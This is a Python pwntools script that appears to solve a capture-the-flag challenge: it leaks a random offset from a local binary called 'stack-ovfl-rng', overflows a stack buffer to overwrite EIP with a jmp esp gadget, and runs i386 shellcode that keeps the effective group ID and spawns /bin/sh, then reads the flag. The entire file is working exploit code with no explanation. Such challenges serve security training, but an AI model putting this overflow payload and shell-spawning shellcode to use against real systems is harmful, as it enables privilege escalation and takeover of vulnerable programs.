from pwn import *
import re

context.arch = 'i386'

shellcode = '''
    .att_syntax
    .att_mnemonic
    
    push $0xca # getegid32
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $0xcc # setregid32
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''

shellcode_bytes = asm(shellcode)

io = process('./stack-ovfl-rng')

# leak the random number
io.recvuntil(b"is ")
leak = int(io.recvuntil(b"!").strip(b"!\n"))

padding = 136 - leak # padding for EIP overwrite
jmp_esp = 0x804878f # gadget

payload = b"A" * padding # padding
payload += p32(jmp_esp) #  overwrite EIP with gadget to redirect execution to payload
payload += b"\x90" * 16 # nop sled
payload += shellcode_bytes

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
